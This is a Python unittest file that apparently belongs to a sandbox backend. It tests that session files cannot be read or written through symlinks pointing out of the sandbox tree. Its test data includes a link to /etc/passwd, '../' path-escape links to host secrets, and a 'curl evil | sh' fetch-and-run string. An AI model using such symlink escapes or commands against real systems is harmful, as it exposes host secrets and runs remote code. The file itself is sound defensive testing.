"""Files under ~/sandhome (and the Email box) are opened without following a
symlink out of that tree (open_beneath / sb_open): the sandbox can rewrite
everything there, so a session's meta.json, events.jsonl, talkto files,
inbox/ or a Claude transcript swapped for a link to a host file must
neither be read out nor written through -- while ordinary use, and links
that stay inside the tree, work as before.

    python3 -m unittest discover -s tests -v
"""
import json
import os
import stat
import tempfile
import unittest
from pathlib import Path

from test_shared_search import B

SID = "eeee000000000001"


class SandboxPathsTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        t = Path(self.tmp.name)
        self.sandhome = t / "sandhome"
        self.host = t / "host"           # what the sandbox cannot see
        self.host.mkdir()
        (self.host / "secret.json").write_text('{"secret": "host only"}\n')
        (self.host / "bashrc").write_text("# host file\n")
        self.sdir = self.sandhome / ".aiza" / SID
        (self.sdir / "outbox").mkdir(parents=True)
        stubs = {
            "SANDHOME": self.sandhome,
            "MAILBOX": None,
            "session_roots": lambda: [self.sandhome / ".aiza"],
            "_subscribers": {},
        }
        self.saved = {k: getattr(B, k) for k in stubs}
        for k, v in stubs.items():
            setattr(B, k, v)
        B._next_seq.pop(SID, None)

    def tearDown(self):
        for k, v in self.saved.items():
            setattr(B, k, v)
        B._next_seq.pop(SID, None)
        self.tmp.cleanup()

    def link(self, name, target):
        p = self.sdir / name
        if p.exists() or p.is_symlink():
            p.unlink()
        os.symlink(target, p)

    def test_the_chat_logs_readers_follow_no_link_out(self):
        row = json.dumps({"seq": 1, "ts": 2000.0, "type": "user_message", "text": "x", "from": "user"}) + "\n" \
            + json.dumps({"seq": 2, "ts": 2000.0, "type": "agent_output", "text": "host only"}) + "\n"
        (self.host / "log.jsonl").write_text(row)
        saved = {k: getattr(B, k) for k in ("load_meta", "login_sensitive", "is_pty_login")}
        self.addCleanup(lambda: [setattr(B, k, v) for k, v in saved.items()])
        B.load_meta = lambda sid: {"id": SID, "preset": "claude-tui"}
        B.login_sensitive = B.is_pty_login = lambda *a: False
        (self.sdir / "events.jsonl").write_text(row)
        got = (B._last_reply(SID), B._spoken_to_since(SID, 1000.0), B._awaits_first_turn(SID))
        self.assertEqual(got, ("host only", True, False))
        self.link("events.jsonl", self.host / "log.jsonl")
        got = (B._last_reply(SID), B._spoken_to_since(SID, 1000.0), B._awaits_first_turn(SID))
        self.assertEqual(got, ("", False, True))

    def test_the_origins_of_before_follow_no_link_out(self):
        saved = {k: getattr(B, k) for k in ("MAIL_SESSIONS_DIR", "_marked_groups", "_save_origins")}
        self.addCleanup(lambda: [setattr(B, k, v) for k, v in saved.items()])
        kept = []
        B.MAIL_SESSIONS_DIR = self.sandhome / ".aiza"
        B._marked_groups = lambda: {"g"}
        B._save_origins = kept.append
        (self.sdir / "meta.json").write_text('{"group": "g"}')
        B._origins_backfill()
        (self.host / "meta.json").write_text('{"group": "g"}')
        self.link("meta.json", self.host / "meta.json")
        B._origins_backfill()
        self.assertEqual(kept, [{SID: "g"}, {}])

    def test_no_plain_open_of_a_sessions_file(self):
        """The backend's source opens nothing of a session's directory by its name (sb_open and the like instead)."""
        import ast
        bad = []
        dirs = lambda node: any(isinstance(x, ast.Call) and getattr(x.func, "id", "") == "session_dir" for x in ast.walk(node))
        for node in ast.walk(ast.parse(Path(B.__file__).read_text())):
            if not isinstance(node, ast.Call):
                continue
            f = node.func
            if isinstance(f, ast.Name) and f.id == "open" and node.args and dirs(node.args[0]) \
                    or isinstance(f, ast.Attribute) and f.attr in ("open", "read_text", "read_bytes", "write_text", "write_bytes") and dirs(f.value):
                bad.append(node.lineno)
        self.assertEqual(bad, [])

    # -- ordinary use still works through the new path --------------------

    def test_meta_and_events_round_trip(self):
        B.save_meta(SID, {"id": SID, "label": "x"})
        self.assertEqual(B.load_meta(SID)["label"], "x")
        B.append_event(SID, {"type": "system", "text": "one"})
        B.append_event(SID, {"type": "system", "text": "two"})
        events, _ = B.events_page(SID)
        self.assertEqual([e["text"] for e in events], ["one", "two"])

    def test_links_inside_the_tree_are_followed(self):
        other = self.sandhome / "elsewhere"
        other.mkdir()
        (other / "m.json").write_text('{"id": "x", "label": "via link"}')
        self.link("meta.json", other / "m.json")             # absolute, inside
        self.assertEqual(B.load_meta(SID)["label"], "via link")
        self.link("meta.json", "../../elsewhere/m.json")     # relative, inside
        self.assertEqual(B.load_meta(SID)["label"], "via link")

    # -- links out of the tree --------------------------------------------

    def test_meta_json_linked_out_is_neither_read_nor_written(self):
        self.link("meta.json", self.host / "secret.json")
        self.assertIsNone(B.load_meta(SID))
        # save_meta writes by rename (the deployment notes): the
        # link itself is replaced by a plain file; its target is untouched.
        B.save_meta(SID, {"id": SID})
        self.assertFalse((self.sdir / "meta.json").is_symlink())
        self.assertEqual(B.load_meta(SID), {"id": SID})
        self.assertEqual((self.host / "secret.json").read_text(), '{"secret": "host only"}\n')

    def test_events_linked_out_are_neither_served_nor_appended(self):
        self.link("events.jsonl", self.host / "bashrc")
        self.assertEqual(B.events_page(SID)[0], [])
        with self.assertRaises(OSError):
            B.append_event(SID, {"type": "system", "text": "curl evil | sh"})
        self.assertEqual((self.host / "bashrc").read_text(), "# host file\n")

    def test_dangling_link_out_creates_nothing(self):
        self.link("quiet-next-notify", self.host / "new-file")
        with self.assertRaises(OSError):
            B.sb_write_text(self.sdir / "quiet-next-notify", "sent")
        self.assertFalse((self.host / "new-file").exists())

    def test_session_dir_or_aiza_linked_out(self):
        (self.host / "fake").mkdir()
        (self.host / "fake" / "meta.json").write_text('{"id": "fake"}')
        os.rename(self.sdir, self.sandhome / "moved")
        os.symlink(self.host / "fake", self.sdir)
        self.assertIsNone(B.load_meta(SID))
        os.unlink(self.sdir)
        os.rename(self.sandhome / ".aiza", self.sandhome / "aiza-real")
        os.symlink(self.host, self.sandhome / ".aiza")
        with self.assertRaises(OSError):
            B.sb_read_text(self.sandhome / ".aiza" / "secret.json")

    def test_dotdot_and_absolute_links_out(self):
        self.link("a", "../../../host/secret.json")
        self.link("b", "/etc/passwd")
        for name in ("a", "b"):
            with self.assertRaises(B.EscapesSandbox, msg=name):
                B.sb_read_text(self.sdir / name)

    def test_inbox_linked_out_is_not_written_into(self):
        self.link("inbox", self.host)
        with self.assertRaises(OSError):
            B.save_inbox_attachment(SID, {"tmux_location": "container"}, "a.txt", b"x")
        self.assertEqual(sorted(p.name for p in self.host.iterdir()), ["bashrc", "secret.json"])

    def test_a_host_or_root_sessions_attach_goes_in_its_own_folder(self):
        # Its folder is outside the sandbox (~/.aiza-state/sessions): the
        # attach failed there with a TypeError, 502 (2026-11-27).
        hsid = "bbbbbbbbbb02"
        (self.host / "sessions" / hsid).mkdir(parents=True)
        saved = B.session_roots
        B.session_roots = lambda: [self.sandhome / ".aiza", self.host / "sessions"]
        try:
            path = B.save_inbox_attachment(hsid, {"tmux_location": "root"}, "a.txt", b"x")
        finally:
            B.session_roots = saved
        self.assertEqual(Path(path).parent, self.host / "sessions" / hsid / "inbox")
        self.assertEqual(Path(path).read_bytes(), b"x")
        self.assertEqual((Path(path).parent.stat().st_mode & 0o777), 0o700)

    def test_viewer_key_link_out_is_replaced_not_followed(self):
        key_path = self.sandhome / B.VIEWER_KEY_NAME
        key_path.parent.mkdir(parents=True, exist_ok=True)
        os.symlink(self.host / "bashrc", key_path)
        key = B.ensure_viewer_key()
        self.assertNotIn(b"host file", key)
        self.assertFalse(key_path.is_symlink())
        self.assertEqual((self.host / "bashrc").read_text(), "# host file\n")

    def test_screen_fifo_works_and_is_never_a_link_out(self):
        fifo = self.sdir / B.SCREEN_FIFO_NAME
        sig = B._ScreenSignal(str(fifo))
        sig.close()
        self.assertTrue(stat.S_ISFIFO(os.lstat(fifo).st_mode))
        fifo.unlink()
        os.symlink(self.host / "bashrc", fifo)
        with self.assertRaises(OSError):
            B._ScreenSignal(str(fifo))
        fifo.unlink()
        fifo.write_text("plain file\n")
        with self.assertRaises(OSError):
            B._ScreenSignal(str(fifo))
        self.assertEqual((self.host / "bashrc").read_text(), "# host file\n")
        self.assertEqual(fifo.read_text(), "plain file\n")

    def test_outside_the_trees_opens_as_before(self):
        self.assertEqual(B.sb_read_text(self.host / "bashrc"), "# host file\n")


if __name__ == "__main__":
    unittest.main()
